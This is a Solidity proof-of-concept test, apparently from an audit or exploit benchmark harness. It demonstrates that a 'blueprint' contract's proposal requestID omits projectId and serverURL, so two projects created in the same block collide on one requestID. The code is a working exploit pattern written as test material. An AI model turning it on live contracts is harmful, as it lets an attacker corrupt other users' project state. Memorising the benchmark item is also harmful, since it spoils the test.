// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_185_L04_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        // The createAgentWithToken path always calls setProjectId(), which requires a
        // fresh projectId, so two createAgentWithToken calls can never share a projectId
        // and therefore can never collide. The closest reachable variant of the same
        // root cause (block.timestamp salt + projectId omitted from the requestID hash)
        // is the proposal-request path, where two different projects with the same
        // base64RecParam in the same block derive the identical requestID.
        address attacker = address(0xBEEF);

        bytes32 pid1 = keccak256("project-1");
        bytes32 pid2 = keccak256("project-2");
        string memory base64RecParam = "base64RecParam";
        string memory serverURL1 = "https://server1.example";
        string memory serverURL2 = "https://server2.example";

        vm.startPrank(attacker);
        bytes32 req1 = blueprint.createProjectIDAndProposalRequest(pid1, base64RecParam, serverURL1);
        bytes32 req2 = blueprint.createProjectIDAndProposalRequest(pid2, base64RecParam, serverURL2);
        vm.stopPrank();

        assertTrue(req1 != bytes32(0), "first request failed");
        assertTrue(req2 != bytes32(0), "second request failed");

        // Same block, same user, same base64RecParam -> requestID collision
        // (projectId and serverURL are omitted from the hash).
        assertEq(req1, req2, "request IDs did not collide");

        // Both projects now share the same requestProposalID.
        (address solver1, bytes32 prop1, ) = blueprint.getProjectInfo(pid1);
        (address solver2, bytes32 prop2, ) = blueprint.getProjectInfo(pid2);
        solver1;
        solver2;
        assertEq(prop1, prop2, "projects do not share requestProposalID");
        assertEq(prop1, req1, "requestProposalID mismatch");
    }
}
